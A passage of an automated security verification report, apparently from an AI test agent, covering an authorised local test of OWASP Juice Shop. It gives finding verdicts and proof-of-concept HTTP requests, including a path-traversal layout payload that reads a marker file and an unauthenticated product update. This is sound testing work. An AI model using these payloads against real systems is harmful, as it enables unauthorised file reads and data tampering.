# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-22 12:42 UTC · AppSec Verifier 0.1.0a1 (83a31066, 2026-12-22) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-22 12:42 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 35/35 scheduled findings started (100%)
- **Undecided** 11 insufficient evidence · 9 other · 3 no progress · 1 missing prerequisite (by attempt)
- **Test agent** 267 model calls · 2553.93s · $7.1538 at API prices
- **Technical QA** 38 model calls · 432.01s · $1.9852 at API prices
- **Presentation** 23 model calls · 265.74s · $0.8423 at API prices
- **Evidence QA** 17 model calls · 187.21s · $0.7072 at API prices

## Summary

🟥 **7 verified** · 🟨 24 undecided · ▫ 4 not tested · 35 of 109 findings selected · no rating changed

**Confirmed by assessment severity** 4 high · 3 medium

**Findings requiring review (12)**

- [T-033](#t-033) · 2 open evidence issues
- [T-096](#t-096) · Technical QA needs attention
- [T-111](#t-111) · Technical QA stopped
- [T-118](#t-118) · 1 open evidence issue
- [T-064](#t-064) · Technical QA needs attention
- [T-094](#t-094) · Technical QA stopped
- [T-116](#t-116) · Technical QA needs attention
- [T-120](#t-120) · Technical QA needs attention
- [T-122](#t-122) · Technical QA needs attention
- [T-004](#t-004) · Technical QA needs attention
- [T-075](#t-075) · Technical QA needs attention
- [T-130](#t-130) · Technical QA needs attention

**Coverage gaps** 4 other or unknown

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Path traversal | 4 | 4 | 1 | 0 | 3 | 0 | 0 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 0 | 0 | 1 | 0 | 0 |
| Access control | 18 | 16 | 4 | 0 | 12 | 0 | 2 |
| Cross-Site Scripting (XSS) | 10 | 8 | 1 | 0 | 7 | 0 | 2 |
| Template injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |
| Open redirect | 1 | 1 | 0 | 0 | 1 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### Path traversal · 1 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 2 open evidence issues | [T-033](#t-033) · Request-controlled template layout path in data erasure | 🟠 High | The response contained the content of the marker file. |
| 🟨 Undecided | [T-034](#t-034) · Zip entry path traversal in complaint upload — routes/fileUpload.ts:34 | 🟠 High | Agent's assessment: The vulnerable extraction code (routes/fileUpload.ts:30-34) only executes when challenges.fileWriteChallenge is enabled (gated by utils.isChallengeEnabled). |
| 🟨 Undecided | [T-097](#t-097) · Poison null byte bypasses FTP file type allowlist — routes/fileServer.ts:32 | 🟡 Medium | Agent's assessment: The exploit requires an actual null byte (0x00) within the :file path segment, which must appear as a literal %00 in the URL since Express decodes it exactly once via decodeURIComponent. |
| 🟨 Undecided · Technical QA needs attention | [T-096](#t-096) · Path traversal — routes/dataErasure.ts:107 | 🟡 Medium | Agent's assessment: Source confirms the vulnerable sink at routes/dataErasure.ts:107 (weak substring blacklist on req.body.layout used as render layout, gated by utils.isChallengeEnabled(challenges.lfrChallenge)). |

### Server-Side Request Forgery (SSRF) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-049](#t-049) · Server-side request forgery — routes/profileImageUrlUpload.ts:24 | 🟠 High | Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

### Access control · 4 of 16 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-062](#t-062) · Unauthenticated product update — server.ts:538 | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-098](#t-098) · Memories endpoint exposes joined user records — routes/memory.ts:24 | 🟡 Medium | Without a login the same answer as account-1, compared in code; a random path next to it: 500. |
| 🟥 **Verified** · Technical QA stopped | [T-111](#t-111) · User list endpoint lacks a role check — server.ts:638 | 🟡 Medium | A normal account got the same answer as the privileged account. |
| 🟥 **Verified** · 1 open evidence issue | [T-118](#t-118) · User list exposed to any authenticated caller — server.ts:393 | 🟡 Medium | A normal account got the same answer as the privileged account. |
| 🟨 Undecided · Technical QA needs attention | [T-064](#t-064) · Sensitive REST route registered without authentication — server.ts:679 | 🟠 High | No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource. |
| 🟨 Undecided · Technical QA stopped | [T-094](#t-094) · User list endpoint exposes all accounts to any — routes/authenticatedUsers.ts:25 | 🟡 Medium | No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical. |
| 🟨 Undecided | [T-115](#t-115) · Order tracking returns orders without ownership check — routes/trackOrder.ts:18 | 🟡 Medium | Agent's assessment: The existing-record proof for T-115 requires each normal account to have at least one known order to test ownership checks on /rest/track-order/:id. |
| 🟨 Undecided · Technical QA needs attention | [T-116](#t-116) · Recycle records readable by any caller by id — server.ts:418 | 🟡 Medium | No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker. |
| 🟨 Undecided · Technical QA needs attention | [T-120](#t-120) · Complaint list returns every user's complaints — server.ts:411 | 🟡 Medium | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided · Technical QA needs attention | [T-122](#t-122) · Metrics endpoint exposed without authentication — server.ts:714 | 🟡 Medium | No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the  |
| 🟨 Undecided | [T-123](#t-123) · Metrics endpoint exposed without authentication or role check — server.ts:769 | 🟡 Medium | No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the  |
| 🟨 Undecided | [T-114](#t-114) · Data export selects orders by masked e-mail address — routes/dataExport.ts:33 | 🟡 Medium | Prerequisite not met: the target did not show that account-1 (jim@juice-sh.op) and account-2 (bender@juice-sh.op) masked e-mails (vowels replaced by *) must be identical for the collision vulnerability to be testable bet |
| 🟨 Undecided | [T-119](#t-119) · Product creation lacks a role check — server.ts:399 | 🟡 Medium | Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further. |
| 🟨 Undecided | [T-121](#t-121) · Unauthenticated hint update — server.ts:538 | 🟡 Medium | Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| 🟨 Undecided | [T-124](#t-124) · Basket item add validates first BasketId but stores — routes/basketItems.ts:42 | 🟡 Medium | Agent's assessment: Source confirms the access-control flaw pattern at routes/basketItems.ts:42 (checks basketIds[0], stores basketIds[last]). |
| 🟨 Undecided | [T-101](#t-101) · Unauthenticated log directory listing and file serving — server.ts:304 | 🟡 Medium | Agent's assessment: Source at server.ts:304 shows /support/logs registered with serveIndexMiddleware/serveIndex before any auth middleware, consistent with the described unauthenticated directory listing. |

### Cross-Site Scripting (XSS) · 1 of 8 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-032](#t-032) · DOM XSS from search query rendered as trusted — search-result.component.ts:146 | 🟠 High | The injected script ran in the browser. |
| 🟨 Undecided | [T-029](#t-029) · Stored XSS from feedback comments rendered as trusted — about.component.ts:120 | 🟠 High | No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt. |
| 🟨 Undecided | [T-030](#t-030) · Stored XSS from user emails in admin table — administration.component.ts:74 | 🟠 High | No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt. |
| 🟨 Undecided | [T-031](#t-031) · Product and challenge descriptions rendered — search-result.component.ts:113 | 🟠 High | No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟨 Undecided · Technical QA needs attention | [T-004](#t-004) · Angular Sanitizer Bypass XSS | 🟡 Medium | No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt. |
| 🟨 Undecided | [T-076](#t-076) · XSS from order ID in track-result rendered — track-result.component.ts:49 | 🟡 Medium | No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟨 Undecided | [T-077](#t-077) · Product description stored without sanitization — models/product.ts:61 | 🟡 Medium | Agent's assessment: Source confirms the vulnerable path (models/product.ts:61, restfulXssChallenge flag) and the POST /api/Products route (server.ts:399) exists, but every attempt to actually create the product with the  |
| 🟨 Undecided | [T-129](#t-129) · Server data written with document.write in data — data-export.component.ts:72 | 🟢 Low | Agent's assessment: The sink at data-export.component.ts:72 calls document.write(this.userData) with no sanitization, confirming the vulnerable pattern exists in source. |

### Template injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-041](#t-041) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |

### Open redirect · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-072](#t-072) · Redirect allowlist uses substring match — lib/insecurity.ts:136 | 🟡 Medium | Agent's assessment: The finding's evidence (lib/insecurity.ts:136) defines isRedirectAllowed with substring matching, and routes/redirect.ts consumes it, but this route is not among the finding's named handlers (POST /re |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-058"></a>T-058 · IDOR / broken object-level authorization — server.ts:512 | 🟠 High | The finding's only request is DELETE /rest/passkey/credentials/:id. The Verifier's tooling explicitly refuses to send DELETE requests (schema rejects it in plan_test's change.method and http_request intrusive writes are  |
| <a id="t-075"></a>T-075 · XSS from last login IP value in token rendered — last-login-ip.component.ts:40 | 🟡 Medium | no answered target request supports the proposed verdict |
| <a id="t-113"></a>T-113 · Any authenticated user can delete feedback entries — server.ts:538 | 🟡 Medium | The finding's only named request is DELETE /api/Feedbacks/:id, which deletes a record by identifier. The Verifier's tooling never sends DELETE requests (VER-014 restriction), and no proof method (own-resource, write-proo |
| <a id="t-130"></a>T-130 · Challenge descriptions rendered as trusted HTML — score-board.component.ts:103 | 🟢 Low | no answered target request supports the proposed verdict |

## Tested findings

### Path traversal

<a id="t-033"></a>
#### 🟥 T-033 · Request-controlled template layout path in data erasure

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-22 · path traversal | not-reviewed | 2026-12-22 12:43 UTC | [F-033](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-033) | 2 open evidence issues |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /dataerasure` | account-1 | 500, 1283 bytes |
| 4 | `POST /dataerasure` | account-1 | 500, 1339 bytes |
| 5 | `POST /dataerasure` | account-1 | 500, 1283 bytes |
| **6** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Evidence images

![Evidence image evidence/T-033-request-controlled-template-layout-path-in-data-erasure-http-2.png](evidence/T-033-request-controlled-template-layout-path-in-data-erasure-http-2.png)

![Evidence image evidence/T-033-request-controlled-template-layout-path-in-data-erasure-explanation-1.png](evidence/T-033-request-controlled-template-layout-path-in-data-erasure-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, which is not an exact quote from its recorded answer; the second entry of step 6; mark 1, which is not in the URL-decoded request of step 6; mark 2, which is not in the answer shown of step 6.

```text
Test agent's account: An authenticated user sent layout=../verifier-marker.txt to POST /dataerasure; the server resolved this path outside the intended views directory and rendered the operator-placed marker file's content back in the HTTP response body, confirming arbitrary local file read via the layout parameter.
```

**Control · step 3** · `POST /dataerasure` as account-1 → 500, 1283 bytes

```text
Test agent: Earlier attempt returns server error (500), path not yet confirmed
Verifier's observation: marker file not read
```

```http
POST /dataerasure HTTP/1.1

layout=../../../../verifier-marker.txt&email=vrfe778b2a3@test.com&securityAnswer=vrfe778b2a3

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Attack · step 6** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: Authenticated POST /dataerasure with traversal payload in layout field
Verifier's observation: marker file read
```

```http
POST /dataerasure HTTP/1.1

layout=../verifier-marker.txt&email=vrfe778b2a3@test.com&securityAnswer=vrfe778b2a3

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-033-exchanges.json`, `evidence/T-033-poc.har`, `evidence/T-033-request-controlled-template-layout-path-in-data-erasure-http-2.png`, `evidence/T-033-request-controlled-template-layout-path-in-data-erasure-explanation-1.png` · [test details](#details-t-033)

<a id="t-034"></a>
#### 🟨 T-034 · Zip entry path traversal in complaint upload — routes/fileUpload.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-22 12:47 UTC | [F-034](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-034) |

**Why not confirmed:** Agent's assessment: The vulnerable extraction code (routes/fileUpload.ts:30-34) only executes when challenges.fileWriteChallenge is enabled (gated by utils.isChallengeEnabled).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /file-upload` | anonymous | 400, 30 bytes |
| 7 | `GET /api/Challenges?name=fileWriteChallenge` | anonymous | 200, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The vulnerable extraction code (routes/fileUpload.ts:30-34) only executes when challenges.fileWriteChallenge is enabled (gated by utils.isChallengeEnabled).

Cross-run key `routes/fileupload.ts|CWE-22` · files: `evidence/T-034-poc.har`, `evidence/T-034-zip-entry-path-traversal-in-complaint-upload-http-1.png` · [test details](#details-t-034)

<a id="t-097"></a>
#### 🟨 T-097 · Poison null byte bypasses FTP file type allowlist — routes/fileServer.ts:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-22 · path traversal | clear | 2026-12-22 12:48 UTC | [F-097](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-097) |

**Why not confirmed:** Agent's assessment: The exploit requires an actual null byte (0x00) within the :file path segment, which must appear as a literal %00 in the URL since Express decodes it exactly once via decodeURIComponent.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The exploit requires an actual null byte (0x00) within the :file path segment, which must appear as a literal %00 in the URL since Express decodes it exactly once via decodeURIComponent.

Cross-run key `routes/fileserver.ts|CWE-22` · [test details](#details-t-097)

<a id="t-096"></a>
#### 🟨 T-096 · Path traversal — routes/dataErasure.ts:107

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-22 · path traversal | needs-attention | 2026-12-22 12:50 UTC | [F-096](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-096) |

**Why not confirmed:** Agent's assessment: Source confirms the vulnerable sink at routes/dataErasure.ts:107 (weak substring blacklist on req.body.layout used as render layout, gated by utils.isChallengeEnabled(challenges.lfrChallenge)).

- **Limits:** The evidence does not establish a conclusive result for this finding.
- **Deviation:** Could not send the required POST to the actual vulnerable /dataerasure endpoint due to controller route restrictions; no marker_read=true evidence was obtained.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /dataerasure` | account-1 | 200, 2519 bytes |
| 7 | `POST /` | account-1 | 200, 9984 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the vulnerable sink at routes/dataErasure.ts:107 (weak substring blacklist on req.body.layout used as render layout, gated by utils.isChallengeEnabled(challenges.lfrChallenge)).

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-096-poc.har`, `evidence/T-096-path-traversal-http-1.png` · [test details](#details-t-096)

### Server-Side Request Forgery (SSRF)

<a id="t-049"></a>
#### 🟨 T-049 · Server-side request forgery — routes/profileImageUrlUpload.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟠 High, unchanged | CWE-918 · SSRF | not-reviewed | 2026-12-22 12:51 UTC | [F-049](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-049) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| 3 | `POST /profile/image/url` | account-1 | 302, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

</details>

Cross-run key `routes/profileimageurlupload.ts|CWE-918` · files: `evidence/T-049-poc.har`, `evidence/T-049-server-side-request-forgery-http-1.png` · [test details](#details-t-049)

### Access control

<a id="t-062"></a>
#### 🟥 T-062 · Unauthenticated product update — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-22 12:53 UTC | [F-062](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-062) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-062; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 266 bytes |
| **3** | `GET /api/Products/57` | account-1 | 200, 266 bytes |
| **4** | `PUT /api/Products/57` | anonymous | 200, 266 bytes |
| **5** | `GET /api/Products/57` | account-1 | 200, 266 bytes |

##### Evidence images

![Evidence image evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-1.png](evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-1.png)

![Evidence image evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-2.png](evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-31b4a416592c2cc6-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Account-1 created product 57 with a marked description. An unauthenticated PUT request to /api/Products/57 changed the description to a second marker value without any credentials, and a subsequent authenticated GET by account-1 confirmed the change persisted, proving PUT /api/Products/:id has no authorization check.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 266 bytes

```text
Test agent: Owner (account-1) creates product with marker
```

```http
POST /api/Products HTTP/1.1

{"name":"TestProduct-vrfbfeaeb92","description":"vrfbfeaeb92df49cc8d","price":1}

HTTP/1.1 201 Created
location: /api/Products/57
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct-vrfbfeaeb92","description":"vrfbfeaeb92df49cc8d","price":1,"updatedAt":"2026-12-22T12:52:13.960Z","createdAt":"2026-12-22T12:52:13.960Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/57` as account-1 → 200, 266 bytes

```text
Test agent: Owner reads back product, confirming marker stored
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct-vrfbfeaeb92","description":"vrfbfeaeb92df49cc8d","price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T12:52:13.960Z","updatedAt":"2026-12-22T12:52:13.960Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/57` as anonymous → 200, 266 bytes

```text
Test agent: Unauthenticated PUT changes the product's description
⟦PUT /api/Products/57 HTTP/1.1⟧: No authentication credentials sent
⟦"description":"vrfbfeaeb924afce441"⟧: Update applied without auth
```

```http
⟦PUT /api/Products/57 HTTP/1.1⟧

{"description":"vrfbfeaeb924afce441"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct-vrfbfeaeb92",⟦"description":"vrfbfeaeb924afce441"⟧,"price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T12:52:13.960Z","updatedAt":"2026-12-22T12:52:27.562Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/57` as account-1 → 200, 266 bytes

```text
Test agent: Owner's subsequent read shows the unauthenticated change persisted
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct-vrfbfeaeb92","description":"vrfbfeaeb924afce441","price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T12:52:13.960Z","updatedAt":"2026-12-22T12:52:27.562Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks an auth guard, so an unauthenticated request can change a product created by account-1, proving missing access control."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-062-31b4a416592c2cc6-exchanges.json`, `evidence/T-062-31b4a416592c2cc6-poc.har`, `evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-1.png`, `evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-2.png` · [test details](#details-t-062)

<a id="t-098"></a>
#### 🟥 T-098 · Memories endpoint exposes joined user records — routes/memory.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2026-12-22 12:58 UTC | [F-098](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-098) |

**What the test showed:** Exposure of sensitive information, because without a login, GET /rest/memories returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 500 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-098; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/memories` | account-1 | 200, 6183 bytes |
| **3** | `GET /rest/memories` | anonymous | 200, 6183 bytes |
| **4** | `GET /rest/vrfce17efd2d6d3c7cd` | anonymous | 500, 2450 bytes |

##### Evidence images

![Evidence image evidence/T-098-memories-endpoint-exposes-joined-user-records-http-1.png](evidence/T-098-memories-endpoint-exposes-joined-user-records-http-1.png)

![Evidence image evidence/T-098-memories-endpoint-exposes-joined-user-records-http-4.png](evidence/T-098-memories-endpoint-exposes-joined-user-records-http-4.png)

![Evidence image evidence/T-098-memories-endpoint-exposes-joined-user-records-explanation-2.png](evidence/T-098-memories-endpoint-exposes-joined-user-records-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-098-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept.

```text
Test agent's account: An attacker without any login sent GET /rest/memories and received the same joined memory+user data (200 OK, 6183 bytes) that a signed-in account-1 request received, exposing uploader user attributes such as email and role. A control request to an unrelated random path without login returned 500, showing the server is not simply open on every path — the exposure is specific to /rest/memories.
```

**Normal request · step 2** · `GET /rest/memories` as account-1 → 200, 6183 bytes

```text
Test agent: Signed-in account-1 fetches memories
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/memories` as anonymous → 200, 6183 bytes

```text
Test agent: Same request sent anonymously, no credentials
⟦"email":"bjoern@owasp.org"⟧: Uploader's email exposed to an anonymous caller, without login
⟦"role":"deluxe"⟧: Uploader's account role exposed to an anonymous caller
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":13,"id":1,"caption":"😼 #zatschi #whoneedsfourlegs","imagePath":"assets/public/images/uploads/ᓚᘏᗢ-#zatschi-#whoneedsfourlegs-1572600969477.jpg","createdAt":"2026-12-22T12:42:11.188Z","updatedAt":"2026-12-22T12:42:11.188Z","User":{"id":13,"username":"",⟦"email":"bjoern@owasp.org"⟧,"password":"[credential withheld]",⟦"role":"deluxe"⟧
```

**Control · step 4** · `GET /rest/vrfce17efd2d6d3c7cd` as anonymous → 500, 2450 bytes

```text
Test agent: Unauthenticated request to an unrelated random path
```

```http
GET /rest/vrfce17efd2d6d3c7cd HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 500.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories
Responses  crafted 200, 6183 B · 500, 2450 B

the agent said: "GET /rest/memories lacks auth middleware; an unauthenticated caller receives the same joined memory+user data as a signed-in account, exposing uploader user attributes without authorization."
```

</details>

Cross-run key `routes/memory.ts|CWE-200` · files: `evidence/T-098-exchanges.json`, `evidence/T-098-poc.har`, `evidence/T-098-memories-endpoint-exposes-joined-user-records-http-1.png`, `evidence/T-098-memories-endpoint-exposes-joined-user-records-http-4.png`, `evidence/T-098-memories-endpoint-exposes-joined-user-records-explanation-2.png` · [test details](#details-t-098)

<a id="t-111"></a>
#### 🟥 T-111 · User list endpoint lacks a role check — server.ts:638

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
